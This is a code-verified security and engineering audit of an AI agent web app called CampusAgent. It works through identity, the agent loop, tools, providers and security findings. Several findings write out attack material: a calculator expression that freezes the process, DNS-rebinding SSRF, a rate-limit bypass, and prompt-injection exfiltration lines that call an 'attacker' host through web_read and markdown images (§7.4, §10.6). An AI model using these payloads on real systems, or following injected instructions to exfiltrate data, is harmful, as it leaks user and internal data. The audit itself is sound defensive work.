# CampusAgent Engineering Audit (code-verified, read-only)

Scope: `CampusAgent/` at HEAD `25e1386`. Every claim comes from reading the code and tests. Nothing was executed (no pytest, no app run). I mark a finding "confirmed" when the code path is unambiguous and "suspected" when it depends on runtime or library behaviour I could not run.

Classification codes: **IV** = implemented and verified by a meaningful test, **IT** = implemented but not tested enough, **PI** = partially implemented, **M** = missing, **BR** = broken or risky, **UN** = unnecessary at current scale.

---

## 0. Executive summary

The core ReAct loop, the tool contract, the provider adapters, and run ownership (IDOR scoping) are well built and well tested. The production controls, however, are weaker than the docs say, and in several places they exist only in the docs:

- **The hosted-trial quota is not enforced.** No `quota_check` is ever wired up. `trial_tools` and the token and per-tool limits are dead config.
- **Rate limiting can be bypassed** by minting identities. It is also keyed on the IP for every frontend user, because it reads only the cookie.
- **The calculator has a GIL-holding CPU/memory DoS** (nested exponentiation).
- **SSRF guards in `web_read` and the custom provider URL are TOCTOU/DNS-rebinding vulnerable.**
- **The startup reaper misses the runs killed by the very deploy that restarts the process.**

Docs overclaim in README "Features": token/per-tool limits, per-identity/per-IP/global trial limits. ROADMAP M10 (prompted-JSON adapter), M11 (router/fallback), M26–M31, M35–M38 and M40–M43 are not implemented.

---

## 1. Directory structure and module responsibilities

| Path | Responsibility |
|---|---|
| `backend/app/main.py` | FastAPI app, lifespan (startup reaper), middleware order (RequestID → SecurityHeaders → CORS outermost), routers |
| `backend/app/api/v1/runs.py` | `POST/GET /runs`, `GET /runs/{id}`, `POST /runs/{id}/cancel`, SSE `/runs/{id}/events`, background executor |
| `backend/app/api/v1/identity_dep.py` | `GET /identity`; `current_identity` dependency (header → `?token=` → cookie) |
| `backend/app/api/v1/providers.py` | `GET /providers` (catalogue), `POST /providers/test` (live probe) |
| `backend/app/api/v1/health.py` | `/health` (liveness, no dependencies), `/health/deps` (DB only) |
| `backend/app/core/` | `config.py` (pydantic-settings), `database.py` (engine/pool), `identity.py` (HMAC token), `rate_limit.py` (slowapi), `reaper.py`, `redaction.py`, `budget.py`, `request_id.py`, `security_headers.py`, `logging.py` (structlog JSON) |
| `backend/app/agent/` | `loop.py` (run_agent/execute_run), `selector.py` (one LLM call → Decision), `prompts.py` (system prompt, observation fencing) |
| `backend/app/llm/` | `base.py` (Protocol, types, error taxonomy), `gemini.py`, `anthropic.py`, `openai_compatible.py`, `manager.py` (trial/BYOK resolution), `url_guard.py`, `catalogue.json` (9 providers, 3 adapters) |
| `backend/app/tools/` | `base.py`, `registry.py`, `executor.py`, `calculator.py`, `knowledge.py` (CampusBrain), `web_search.py` (Tavily), `web_read.py` (httpx/selectolax or Firecrawl) |
| `backend/app/models/`, `repositories/` | `runs` and `steps` ORM; `RunRepository` with mandatory identity scoping |
| `backend/app/eval/` | `golden.json` (12 goals), `metrics.py`, `runner.py` (live-only) |
| `backend/cli.py`, `verify.py` | argparse CLI (run/tools/runs/trace/eval); live end-to-end checks |
| `frontend/src` | React 18 + Vite; `api/client.ts`, `api/identity.ts` (token in localStorage), `hooks/useRunStream.ts` (SSE with polling fallback), pages Home/RunView/Settings |
| `spike/` | M0 provider evaluation scripts and results. Throwaway code that is not imported by the app. |

---

## 2. API endpoints, identity, ownership

| Method | Path | Rate limit | Identity | Owner-scoped | Notes |
|---|---|---|---|---|---|
| GET | `/health` | none | none | n/a | always `{"status":"ok"}` (`health.py:27-35`) |
| GET | `/health/deps` | none | none | n/a | DB `SELECT 1` only. Does **not** check CampusBrain, although ROADMAP M5 says it should. |
| GET | `/api/v1/identity` | **none** | mint/echo | n/a | `identity_dep.py:71-84` |
| POST | `/api/v1/runs` | 10/min | `current_identity` | creates with `identity=key` | `runs.py:156-216`; `resolve(context)` is called **without quota_check** (`runs.py:183`) |
| GET | `/api/v1/runs` | 120/min | yes | yes (repo scoped) | `runs.py:291-326` |
| GET | `/api/v1/runs/{id}` | 120/min | yes | yes | `runs.py:265-288` |
| POST | `/api/v1/runs/{id}/cancel` | 120/min | yes | yes | `runs.py:329-357` |
| GET | `/api/v1/runs/{id}/events` | **none** | yes (`?token=`) | yes, checked before streaming | `runs.py:367-486` |
| GET | `/api/v1/providers` | 120/min | none | n/a | catalogue with tool-capable models only |
| POST | `/api/v1/providers/test` | 10/min | yes | n/a | one real provider call with the user's key/base_url |

**How identity works.** `core/identity.py:74-103` builds the token as `subject.issued_at.HMAC-SHA256(app_secret)[:32 hex]`. It is valid for 90 days, verified with `compare_digest`, and the quota/owner key is `sha256(subject)[:32]` (`identity.py:56-63`). `token_from_request` (`identity_dep.py:37-42`) checks the `X-Identity` header, then `?token=`, then the `cb_identity` cookie. An invalid or expired token **silently mints a new identity** (`identity.py:106-117`).

The cookie is set `httponly`, with `SameSite=None; Secure` over https and `Lax` otherwise (`identity_dep.py:55-63`). The frontend keeps the token in localStorage (`frontend/src/api/identity.ts:31-44`) and sends it as `X-Identity`. For SSE it puts it in the URL (`client.ts:106-110`).

**Ownership.** `RunRepository.__init__` requires `identity`, and `_scope()` filters on `tenant_id` and `identity` (`run_repository.py:41-63`). Runs with `identity=NULL` (CLI/legacy) are unreachable over HTTP. That is correct fail-closed behaviour and is tested (`test_runs_api.py:290`).

| # | Finding | Evidence | Class | Pri |
|---|---|---|---|---|
| 2.1 | The IDOR fix holds: every run endpoint goes through the scoped repo. SSE authorises before the generator, and each poll re-scopes with `owner_key`. | `runs.py:273,312,348,393,418`; tests `test_runs_api.py:261,279,290`, `test_f0_endpoints.py:61,73,94,236`, `test_identity_transport.py:53,65` | IV | — |
| 2.2 | `repo.steps(run_id)` is **not** identity-scoped (tenant only). It is safe today because every caller first calls `repo.get()`. That is a latent footgun for the next endpoint. | `run_repository.py:191-198` | BR (latent) | P2 |
| 2.3 | **The token never refreshes; expired or rotated tokens orphan runs.** `ensureIdentity()` returns any stored token without validating it. The server silently mints a new identity for an invalid token and never tells a header-based client. After 90 days, or after `APP_SECRET` rotation, every `POST /runs` creates a run owned by an identity the browser never learns, so `GET /runs/{id}` returns 404. Confirmed. | `identity.ts:31-33`; `identity.py:106-117`; `identity_dep.py:45-64` | BR | P1 |
| 2.4 | The token sits in the SSE query string, so it lands in access logs (uvicorn access log is routed to JSON stdout) and proxy logs. This is acknowledged in the docstring. | `identity_dep.py:21-24`; `logging.py:51-54` | BR (accepted) | P2 |
| 2.5 | CSRF on cancel through the cookie fallback: `POST /runs/{id}/cancel` has no body, so a cross-site form POST carries the `SameSite=None` cookie. No preflight is needed, and a victim's running run gets cancelled. | `identity_dep.py:37-42,61`; `runs.py:329` | BR | P3 |
| 2.6 | `APP_SECRET` has no minimum-length or entropy validation. A weak secret makes tokens forgeable, which means IDOR. | `config.py:106` | IT | P2 |
| 2.7 | `session_id` has no `max_length`, but the column is `String(64)`. A longer value causes a DB DataError and an HTTP 500, after the provider has already been resolved. Confirmed by code. | `runs.py:91`; `models/run.py:70` | BR | P2 |

---

## 3. DB schema and migrations

- **`runs`** (`models/run.py:52-122`): id BIGINT, tenant_id, session_id(64), goal, mode(16), provider_name(32), model(128), identity(64), status varchar(32) with no CHECK, plan JSONB, plan_version, final_answer, error, step_count, prompt/completion tokens, cost_usd NUMERIC(10,6), heartbeat_at, started_at, finished_at, created_at. Indexes: `(tenant_id,status)`, `(tenant_id,session_id)`, `(status,heartbeat_at)`.
- **`steps`** (`models/step.py:67-112`): append-only. Columns: run_id FK `ON DELETE CASCADE`, tenant_id, idx, kind, tool_name, input/output JSONB, error, model, tokens, latency_ms, created_at. Constraints and indexes: `UNIQUE(run_id,idx)` plus `ix_steps_run_idx(run_id,idx)`, and `ix_steps_tenant_kind`.
- **Migration chain**: `f7e05f82a5b2` (base) → `22a9ea4d64f6` (adds mode/provider_name/model/identity). It is linear and healthy, and it matches the models. `env.py` imports `app.models` and sets `compare_type` and `compare_server_default`. CI runs `alembic upgrade head` against Postgres 16.

| # | Finding | Evidence | Class | Pri |
|---|---|---|---|---|
| 3.1 | There is no index on `runs.identity`, but `list_runs` and `count` filter on `tenant_id + identity` and order by `id desc`. This becomes a sequential scan as the table grows. | `run.py:117-122`; `run_repository.py:127-137` | BR | P2 |
| 3.2 | `ix_steps_run_idx` duplicates the index Postgres already builds for `uq_steps_run_idx`. | `step.py:109-110`; migration `f7e05f82a5b2:63-65` | UN | P3 |
| 3.3 | `plan`, `plan_version`, `cost_usd` and the statuses `AWAITING_APPROVAL`, `REJECTED`, `TIMED_OUT`, `PLANNING`, plus StepKinds `PLAN` and `REFLECTION`, are placeholders that are never written. | grep shows no writers | PI | P3 |
| 3.4 | There is no retention or cleanup of runs and steps. Each step stores the full observation JSON, up to about 20k characters for `knowledge_read_document`. | `loop.py:260-266` | M | P2 |

---

## 4. Agent loop

**Files and functions.** `agent/loop.py`: `run_agent()` (`:63-118`) creates a run, then `execute_run()` (`:121-284`) runs a `while True` loop:
1. `db.refresh(run)` and a cancel check (`:172-179`).
2. `budget.check()` (`:181-192`).
3. A one-time budget warning (`:195-197`).
4. `budget.consume()` and then `selector.next_action()` (`:199-203`).
5. Branch on DONE, FAILED, RETRY or ACT.

On ACT it persists the THOUGHT, TOOL_CALL and OBSERVATION steps and appends a text-rendered assistant/user exchange (`:243-284`).

| # | Topic | Finding | Evidence | Class | Pri |
|---|---|---|---|---|---|
| 4.1 | Step and wall-clock limits | `RunBudget(max_steps, max_wall_clock_seconds)`. BYOK uses 15 steps/300s from settings; trial uses `trial_max_steps=4`. Retries consume steps because `consume()` runs before `next_action`. Wall clock is only checked at the top of an iteration, so a run can overrun by one LLM (90s) plus tool (≤65s) cycle. The loop is bounded. | `budget.py:31-62`; `manager.py:239-242`; `loop.py:181-199` | IV (`test_agent_loop.py:66,75,235,250`) | — |
| 4.2 | Token, cost and per-tool limits | `max_tokens_per_run`, `trial_max_tokens` and `max_calls_per_tool` are defined but **never read**. `budget.py:12-14` says token/cost accounting is "DEFERRED", yet README claims "limits on steps, tokens, wall-clock time and calls per tool". | `config.py:92-94,128`; grep | M (doc overclaim) | P1 |
| 4.3 | Stop conditions | DONE: text with no tool call, either after any observation or when the text is ≥40 chars. FAILED: permanent or unknown provider error. Also: 3 consecutive RETRYs, budget exhausted, or cancelled. | `selector.py:117-184`; `loop.py:43,225-239` | IV | — |
| 4.4 | Premature completion | Once `has_evidence` is true, **any** non-empty text counts as the final answer, including "Let me search again". | `selector.py:174-175` | BR (quality) | P3 |
| 4.5 | Tool-call parsing and validation | Adapters normalise arguments to a dict, and `LLMParseError` is raised on bad JSON (`openai_compatible.py:213-223`). The executor validates with `args_model.model_validate` (pydantic) and returns a short repair message (`executor.py:56-62`). The JSON Schema sent to the model is derived from the same pydantic model (`base.py:75-78`). | — | IV (`test_tools.py:80`, `test_provider_manager.py:300-366`) | — |
| 4.6 | Repair | `LLMParseError` becomes a RETRY whose error text is the repair instruction, appended as a user turn. Groq `tool_use_failed` and `failed_generation` are quoted back. The hallucinated-tool case gets RETRY with the list of real names. There is no backoff between retries. | `selector.py:79-103,127-140`; `loop.py:238`; `openai_compatible.py:167-183` | IV (`test_agent_loop.py:292,316`) | — |
| 4.7 | Transient-error retry with no backoff | A 429 becomes an immediate re-call, so three quick retries can kill the run. | `selector.py:104-106`; `loop.py:225-239` | BR | P2 |
| 4.8 | Planning and replanning | None. `plan` columns are unused. | grep | M | P3 |
| 4.9 | Reflection | None (StepKind.REFLECTION unused). | — | M | P3 |
| 4.10 | Parallel tool execution | None. `Completion.tool_call` takes `tool_calls[0]` and **silently drops** any other calls. | `llm/base.py:98-102`; `selector.py:124` | M (by design) | P3 |
| 4.11 | Context management and compaction | `messages` grows for the whole run with no compaction or token ceiling. Observations are capped per tool: web_read 8k chars, read_document 20k, Tavily 1.2k per result, generic JSON 4k. `knowledge_search` `rendered` with `top_k ≤ 20` is uncapped. | `loop.py:147,275-284,289-302`; `knowledge.py:71-93` | M (M36) | P2 |
| 4.12 | Memory | Short-term memory is the in-process `messages` list. It is **not** rebuilt from `steps`, although the docs say "the prompt is rebuilt from it". There is no long-term or session memory (`session_id` is stored but never read). | `loop.py:147`; `step.py:5` vs code | PI / M (M37) | P3 |
| 4.13 | Token accounting gap | RETRY steps are stored without the tokens that call consumed, so run totals undercount. | `loop.py:227` vs `selector.py:117-122` | BR | P2 |
| 4.14 | Partial answer | `_best_effort()` returns the last assistant message, which is usually the literal `Calling X with {...}` text from `render_action`. | `loop.py:316-326`; `prompts.py:52-65` | BR (UX) | P3 |
| 4.15 | Cancel race | Cancellation is checked only at the top of an iteration. If the same iteration ends with DONE, `_finish(COMPLETED)` overwrites the CANCELLED status (`repo.finish` writes status unconditionally). The loop honouring cancel is not tested at all; API tests stub out the background task. | `loop.py:172-213`; `run_repository.py:112-125`; `test_runs_api.py:163` | IT / BR | P2 |

---

## 5. Durability

- **Execution model.** Runs execute **in-process** through FastAPI `BackgroundTasks` (`runs.py:208`). There is no queue and no worker. Because `_execute_in_background` is a sync function, Starlette runs it in the AnyIO threadpool (default 40 tokens). That pool is shared with every sync endpoint and with the SSE `run_in_threadpool` polls. Each run also holds one pooled DB session for its whole life (`runs.py:225`; pool size 5 + 15 overflow, `pool_timeout` 10s, `database.py:32-37`).
- **Crash mid-run.** There is no checkpoint or resume (M35 missing). Steps are committed one by one (`run_repository.py:188`), so the trace survives. The run row stays `running` until the reaper finishes it.
- **Reaper.** `reap_stale_runs()` runs **only at startup** (`main.py:32-51`). It marks FAILED any run in created/planning/running whose `heartbeat_at` is older than 15 minutes, or that has no heartbeat and `created_at` older than 15 minutes (`reaper.py:34-63`).
- **Cancellation.** It is cooperative and checked at the top of each iteration (§4.15). In-flight tool threads are abandoned, not killed.
- **Timeouts.** Each tool has its own timeout through the ThreadPoolExecutor (`executor.py:75-85`). LLM calls use the httpx 90s timeout. The run has a 300s wall clock.
- **Idempotency.** `POST /runs` has none: no Idempotency-Key and no dedupe.

| # | Finding | Evidence | Class | Pri |
|---|---|---|---|---|
| 5.1 | **The startup reaper misses runs killed by the deploy that restarted the process.** Those runs have a heartbeat seconds old, which is under 15 minutes, so they are not reaped. The reaper never runs again, so they stay `running` forever until some later restart happens 15 or more minutes after they died. Confirmed. Reaper tests only cover synthetic timestamps. | `reaper.py:14-16,34`; `main.py:40-43`; `test_production_controls.py:91-134` | BR | P1 |
| 5.2 | Concurrency exhaustion DoS: about 20 concurrent runs exhaust the DB pool, and about 40 exhaust the AnyIO threadpool. After that, every sync endpoint and SSE poll hangs or 500s. Combined with the rate-limit bypass (§10.2), this is trivially reachable. There is no global concurrent-run cap. | `database.py:32-37`; `runs.py:208,225,440` | BR | P1 |
| 5.3 | No graceful shutdown. There is no drain or cancel of in-flight runs on SIGTERM and no `--timeout-graceful-shutdown`. Combined with 5.1, runs get stranded. | `Dockerfile` CMD; grep finds no shutdown handling | M | P1 |
| 5.4 | No resume or checkpoint (M35). | — | M | P2 |
| 5.5 | No idempotency on `POST /runs`, so a double submit makes two runs and spends twice. | `runs.py:156-216` | M | P2 |
| 5.6 | `ToolExecutor` creates a new `ThreadPoolExecutor(4)` per run and never shuts it down. Timed-out tool threads keep running. Each provider creates an `httpx.Client` per run and never closes it. | `executor.py:40`; `openai_compatible.py:91`; `gemini.py:77`; `anthropic.py:76` | BR | P2 |

---

## 6. SSE

Implementation is at `runs.py:367-486`. On each request the endpoint:
- authorises first, so an unauthorised stream returns 404 on the wire;
- every 0.5s polls in a threadpool, opening a fresh session per poll (`poll()` `:397-431`);
- emits `event: run` once, `event: step` with `id: <idx>`, then `event: done` or `event: error`;
- sends a `: keepalive` comment every 12s while idle;
- gives up after 180s with no new step (`STREAM_IDLE_TIMEOUT`);
- resumes from `Last-Event-ID` as `after` (a malformed value means -1);
- sets `Cache-Control: no-cache` and `X-Accel-Buffering: no`.

The stream is a summary: observation previews are capped at 600 chars (`:489-526`). The DB trace is the event store. On disconnect, Starlette cancels the generator; there is no server-side state.

| # | Finding | Evidence | Class | Pri |
|---|---|---|---|---|
| 6.1 | Resume, keepalive, 404-before-stream, summarisation and proxy headers all work. | `test_runs_api.py:321,350,381,422,444,468,480`; `test_identity_transport.py:65` | IV | — |
| 6.2 | Each poll loads **all** steps, including full JSON outputs, and filters `idx > after` in Python. The docstring claims `WHERE idx > n`. The cost is O(steps × output size) every 0.5s per open stream. | `runs.py:425`; `run_repository.py:191-198` | BR | P2 |
| 6.3 | The SSE endpoint has **no rate limit** and no cap on concurrent streams per identity. Each stream costs 2 DB round-trips per second. | `runs.py:367` (no `@limiter.limit`) | BR | P1 |
| 6.4 | A 180s idle timeout ends the stream with an in-band `error`. The frontend treats that as terminal and closes, even if the run is still alive. | `runs.py:462-464`; `useRunStream.ts` error handler | BR | P3 |
| 6.5 | The polling fallback renders tool-call arguments from `output`, but arguments live in `steps.input`, and `StepView` doesn't even expose `input`. After a fallback, tool arguments are blank. | `runs.py:104-109`; `useRunStream.ts:217-218` | BR | P2 |

---

## 7. Tool registry

Registration is by decorator (`registry.py:36-99`). It enforces one pydantic args parameter, rejects ordering words such as "FIRST", and rejects duplicate names. The executor (`executor.py`) handles unknown tool → failure, validation error → failure, timeout → `down`, exception → failure, and caches successful idempotent calls per run.

| Tool | Schema (pydantic) | Calls | Timeout | Side effects |
|---|---|---|---|---|
| `calculator` | `expression: str ≤200` | local AST `eval` | 5s | none |
| `knowledge_search` | `query 1..500`, `top_k 1..20` | `POST {KB}/api/v1/search` | 65s (client 30s ×2 + 2s sleep) | read-only |
| `knowledge_list_documents` | `status: str \| None = "processed"` | `GET {KB}/api/v1/documents` | 65s | read-only |
| `knowledge_read_document` | `document_id:int`, `page_from`/`page_to` | `GET {KB}/api/v1/documents/{id}/text` | 65s | read-only |
| `web_search` | `query 1..400`, `max_results 1..10` | Tavily `POST /search` | 35s (client 30s) | read-only (spends Tavily quota) |
| `web_read` | `url ≤2000` | built-in httpx GET, or Firecrawl `POST /v1/scrape` | 55s | **outbound GET to an arbitrary URL, which can carry data out** |

SSRF protection in `web_read` (`web_read.py:57-203`): only http/https schemes; `getaddrinfo` checked with `ip.is_global` on every hop; redirects followed manually with each hop re-validated (max 3); content type limited to `text/html`, `text/plain` or `xhtml`; 4MB streaming cap; 8k-char output. Firecrawl validates the entry URL only, and its redirects run on Firecrawl's infrastructure.

| # | Finding | Evidence | Class | Pri |
|---|---|---|---|---|
| 7.1 | **Calculator CPU/memory DoS, confirmed by code reading (not executed).** The exponent check only requires a literal ≤100 on the immediate right operand. `((((9**99)**99)**99)**99)`, 25 characters, passes validation and computes 9^(99⁴), about 9×10⁷ digits. Big-int multiplication holds the GIL inside one C call, so the 5s executor timeout cannot pre-empt it. The single uvicorn process (event loop plus all threads) freezes for minutes; one more nesting level means OOM. Any caller can trigger it, including BYOK users on a free Gemini key, or trial runs where calculator is in the trial set. Separately, `(9**99)**99`, about 9.4k digits, exceeds Python 3.12's 4300-digit int→str limit when the step is JSON-serialised or summarised. That `ValueError` escapes the "never raises" loop and the run crashes. The tests cover only `2 ** 10000000`. | `calculator.py:116-122,139`; `loop.py:262-270,313`; `test_calculator.py:65` | BR | **P0** |
| 7.2 | **DNS-rebinding TOCTOU in `web_read`.** `_check_host` resolves via `getaddrinfo`, but httpx then connects by hostname and resolves again. A rebinding domain (public IP on the first answer, then 169.254.169.254 or 10.x on the second) defeats the check on every hop. The response text, up to 8k chars of html/plain, goes back into the trace, which the attacker can read through `GET /runs/{id}` and SSE previews. The attacker only has to prompt "read http://rebind.attacker/…". Code-confirmed. Impact depends on what the Render network exposes; GET only. | `web_read.py:64-79,174-176` | BR | **P0** (impact environment-dependent) |
| 7.3 | `web_read` and Tavily are available in trial runs (`trial_tools` is never enforced), even though PROVIDER_ARCHITECTURE and config say trial is limited to `knowledge_search,calculator`. | `config.py:132,143`; grep finds no use of `trial_tool_names` | M | P1 |
| 7.4 | Prompt-injection containment. All tools are read-only, which is the documented containment. However, `web_read` is an **exfiltration channel**: an injected page or document can instruct `web_read("https://attacker/?d=<goal or retrieved docs>")`. The observation fence `<observation … trusted="false">` is not escaped, so a body containing `</observation>` closes it early. There is no red-team test (M43). | `prompts.py:68-93`; `web_read.py:1-27` | PI | P1 |
| 7.5 | `knowledge_list_documents` passes a free-form `status` (the model can request non-processed documents), and `knowledge_read_document` takes any `document_id`. Anonymous public users therefore get read access to **every** CampusBrain document the service key's org can see. Confirm that this is intended. | `knowledge.py:327-405` | BR (policy) | P1 |
| 7.6 | Executor caching, timeout and validation behave as documented. | `test_tools.py:74-182` | IV | — |
| 7.7 | There is no per-tool call cap (`max_calls_per_tool` unused). Only identical-argument calls are deduplicated by the cache. | `executor.py:64-73` | M | P2 |
| 7.8 | Firecrawl calls `httpx.post` with no client reuse, and `raise_for_status` maps 402/429/5xx to `down`. This is tested. | `web_read.py:131-162`; `test_web_read.py:189-245` | IV | — |

---

## 8. Provider layer

**Interface.** `LLMProvider` is a Protocol with `name`, `model`, and `complete(messages, tools, temperature) -> Completion` (`llm/base.py:175-201`). The supporting types are Message (system/user/assistant only), ToolSpec, ToolCall, Usage and Completion(raw). The error taxonomy is `LLMTransientError`, `LLMPermanentError` and `LLMParseError` (`base.py:119-141`). `parse_json_response` turns a non-JSON 200 into a permanent error (`:144-172`).

**Adapters.**
- `gemini.py` translates the schema to the OpenAPI subset, maps roles to systemInstruction/model, and classifies errors with prose markers.
- `anthropic.py` pins the API version to 2023-06-01, classifies by error `type` first, and treats 529 as transient.
- `openai_compatible.py` handles 7 catalogue providers plus custom. It classifies by `code` first, then prose; maps Groq `tool_use_failed` to ParseError; treats OpenRouter "free-models-per-day" as permanent; and supports bearer, `header:X` or no auth.

**Manager.** `build_provider` picks the adapter from catalogue data. `resolve` handles BYOK with no fallback to the hosted key (rule 2), and trial using the hosted key with 4 steps (`manager.py:113-251`).

| # | Finding | Evidence | Class | Pri |
|---|---|---|---|---|
| 8.1 | Error normalisation is solid and well tested. | `test_gemini.py`, `test_anthropic.py`, `test_provider_manager.py:272-439`, `test_llm_base.py` | IV | — |
| 8.2 | **No retries or backoff in the provider layer, and no fallback router (M11 missing).** `LLM_PRIMARY_PROVIDER`/`FALLBACK` are validated at startup, which **forces** both `GEMINI_API_KEY` and `OPENROUTER_API_KEY` to be set, but nothing else uses them. `tenacity` is pinned but never imported. | `config.py:44-45,185-207`; `requirements.txt` | M / UN | P2 |
| 8.3 | No streaming, async or token-level streaming support (sync httpx only). | `base.py:194-200` | M | P3 |
| 8.4 | Tokens are taken from vendor usage per step. Cost tracking does not exist (`cost_usd` is always 0). Capability metadata is limited to `supports_tools` per model in the catalogue. There are no context-window or price fields. | `run.py:104`; `catalogue.json` | PI | P2 |
| 8.5 | **Custom base-URL SSRF has the same DNS-rebinding TOCTOU as web_read.** `validate_provider_url` resolves once at build time and httpx re-resolves at request time. The path and query are attacker-controlled: base_url `http://h/x?` plus `/chat/completions`. On a non-200, up to 220 chars of the internal response body are returned to the caller by `POST /providers/test` and stored in run errors. This is POST only. Redirects are not followed (httpx default). | `url_guard.py:51-69`; `manager.py:139-147`; `openai_compatible.py:138,149,243-245`; `providers.py:147-151` | BR | P1 |
| 8.6 | `base_url` is honoured for **any** provider (for example `provider:"openai"` with an arbitrary public `base_url`), not only for entries with `allows_custom_base_url`. `BYOK_ALLOW_CUSTOM_BASE_URL` is never read, so the SSRF surface cannot be switched off. | `manager.py:132,139`; `config.py:136` | BR | P2 |
| 8.7 | Redaction knows the server's own keys by value but not the per-request BYOK key. A custom endpoint whose key has an unusual shape and gets echoed in an error would be persisted. | `redaction.py:49-63` | PI | P2 |
| 8.8 | **Reuse as a shared gateway.** `base.py`, the 3 adapters, `url_guard.py` and `catalogue.json` are close to standalone: httpx only, no vendor SDKs. Blockers: `GeminiProvider` reads `get_settings()` (`gemini.py:70-74`) and falls back to the server `GEMINI_API_KEY` when the key is empty; `manager.py` couples to `RunBudget`, settings and trial semantics. It also lacks retries, async, streaming, cost tables, and a native tool-result role (transcripts are plain text). Extract `base.py` + adapters + `url_guard` as a package, inject config, and add a router with retry/backoff and per-call cost. | — | — | P2 |

---

## 9. CampusBrain integration

`knowledge.py` is the only consumer. `KnowledgeClient` (`:102-263`) works as follows:
- **Search**: `POST {KNOWLEDGE_BASE_URL}/api/v1/search` with body `{query, top_k, mode:"hybrid"}`.
- **List**: `GET /api/v1/documents?status=`.
- **Read**: `GET /api/v1/documents/{id}/text?page_from=&page_to=`.
- **Auth**: header `X-API-Key: KNOWLEDGE_BASE_API_KEY`.
- **Tenant/org**: no tenant or org is sent. The org is chosen server-side by CampusBrain's `SERVICE_API_KEY_ORG_ID`, per the contract.
- **Timeout**: `KNOWLEDGE_TIMEOUT` 30s with one retry after a fixed 2s sleep on network errors, 5xx or 429.
- **Error handling**: 401/403 fail fast with an actionable message; other 4xx return the first 200 chars of the body; 413 surfaces `detail`. Everything becomes `ToolResult.down(...)`, i.e. "unavailable", never an empty corpus. Hits are mapped to the local `Passage` type, and malformed hits are skipped.

| # | Finding | Evidence | Class | Pri |
|---|---|---|---|---|
| 9.1 | Endpoints, header and response shapes match INTEGRATION_CONTRACT §P1-CHANGE-1..3. P1-CHANGE-4 (scope filters) is correctly not used. | `INTEGRATION_CONTRACT.md:126,159,213`; `knowledge.py:131-133,165,189` | IV (`test_knowledge.py`, 15 tests) | — |
| 9.2 | The list call does not send `limit`/`offset`, so only the server default (100 per the contract) is ever seen. There is no pagination. | `knowledge.py:164-166` | PI | P3 |
| 9.3 | An empty `KNOWLEDGE_BASE_API_KEY` sends `X-API-Key: ""`. The default is `""` with no startup validation. | `config.py:70`; `knowledge.py:132` | BR (minor) | P3 |
| 9.4 | `response.json()` on a 200 non-JSON body raises `ValueError`. The executor catches it as a generic failure, not as "unavailable". | `knowledge.py:143,215` | BR (minor) | P3 |
| 9.5 | `/health/deps` does not probe CampusBrain (ROADMAP M5 says it should). | `health.py:38-67` | PI | P2 |

---

## 10. Security

| # | Finding | Evidence | Class | Pri |
|---|---|---|---|---|
| 10.1 | **The hosted-trial quota is not enforced. Confirmed.** `resolve(context)` is called with no `quota_check` (`runs.py:183`), and no quota implementation exists anywhere: no `hosted_usage` table, no quota.py, and grep finds no use of `trial_runs_per_identity`, `trial_runs_per_ip` or `trial_global_daily_runs`. The trial token budget and trial tool set are also unused. If `HOSTED_API_KEY` is set, any anonymous `POST /api/v1/runs {"goal":...}` without `byok` spends the hosted key. The only brake is the 10/min rate limit, which 10.2 shows is bypassable. The UI requires BYOK (`Home.tsx:111`), but the API does not. The test `test_trial_exhaustion_is_429…` monkeypatches `resolve` to raise, so it only covers the HTTP mapping and gives false assurance. README and PROVIDER_ARCHITECTURE claim these limits exist. | `manager.py:214-218`; `config.py:122-132`; `test_runs_api.py:193` | M / BR | **P0** (cost; conditional on HOSTED_API_KEY being set) |
| 10.2 | **Rate-limit bypass, confirmed.** `rate_limit_key` reads only the cookie (`rate_limit.py:38-42`). (a) `GET /identity` is unlimited and stateless, so a script can fetch a fresh token and send it as `Cookie: cb_identity=…` on every request, getting a new 10/min bucket each time. Unlimited run creation follows, which feeds 10.1 and §5.2. (b) Legitimate frontend users send `X-Identity` (often without a cookie, since third-party cookies are blocked), so they are keyed **by IP**. That is the campus-NAT failure the module's own docstring warns about. (c) Suspected: uvicorn 0.30.x `--forwarded-allow-ips='*'` trusts the left-most, client-supplied `X-Forwarded-For`, which makes the IP key spoofable too. That depends on uvicorn and Render header behaviour and is unverified. | `rate_limit.py:31-42`; `identity_dep.py:71`; `Dockerfile` CMD; test `test_runs_api.py:115` checks the cookie path only | BR | **P0** (combined with 10.1 and 5.2) |
| 10.3 | Identity forgery: HMAC-SHA256 with a 128-bit tag and constant-time compare; tamper and expiry are rejected. Not forgeable unless `APP_SECRET` is weak (§2.6). | `identity.py:70-103`; tests `test_runs_api.py:18-72` | IV | — |
| 10.4 | IDOR: all run endpoints are owner-checked (§2.1). | — | IV | — |
| 10.5 | SSRF: see §7.2 (web_read rebinding, P0) and §8.5 (provider URL rebinding, P1). Static private, loopback and link-local checks plus redirect re-validation are tested. | `test_web_read.py:32-130`; `test_provider_manager.py:213-270` | IT | — |
| 10.6 | **Prompt-injection exfiltration through the rendered answer.** `ReactMarkdown` renders model output with default components, so `![x](https://attacker/?q=…)` loads automatically when the answer is viewed. There is no frontend CSP (`vercel.json` only has rewrites) to block `img-src`. Injected web or KB content can therefore exfiltrate the goal and retrieved text without a click. Script XSS is not possible: no `rehype-raw`, react-markdown 10 sanitises URLs, and other output goes through JSX text. | `RunView.tsx:163`; `frontend/vercel.json` | BR | P1 |
| 10.7 | Source-card `href={source.url}` takes Tavily URLs. React 18 does not block `javascript:` hrefs, but they are low-likelihood from Tavily. | `SourcesRail.tsx:58` | BR (minor) | P3 |
| 10.8 | CORS: the default is `*`, which disables credentials. A regex option exists and is anchored per the docs. Allowed methods are GET/POST/OPTIONS. Because auth uses a header token, CORS is not the access-control boundary. | `main.py:85-106`; `config.py:154-169` | IT | P3 |
| 10.9 | Security headers on the API: nosniff, `X-Frame-Options: DENY`, `Referrer-Policy: no-referrer`, and CSP `default-src 'none'` except on docs pages. There is no HSTS (Render/edge may add it). The frontend has **no** security headers. | `security_headers.py:19-27` | PI | P2 |
| 10.10 | Redaction runs on write: run answer/error and step input/output/error, using shape patterns plus known server secrets. It is tested end-to-end against the DB. Logs are not redacted, but almost nothing is logged. | `redaction.py`; `run_repository.py:122-123,165-174`; `test_production_controls.py:23-86` | IV | — |
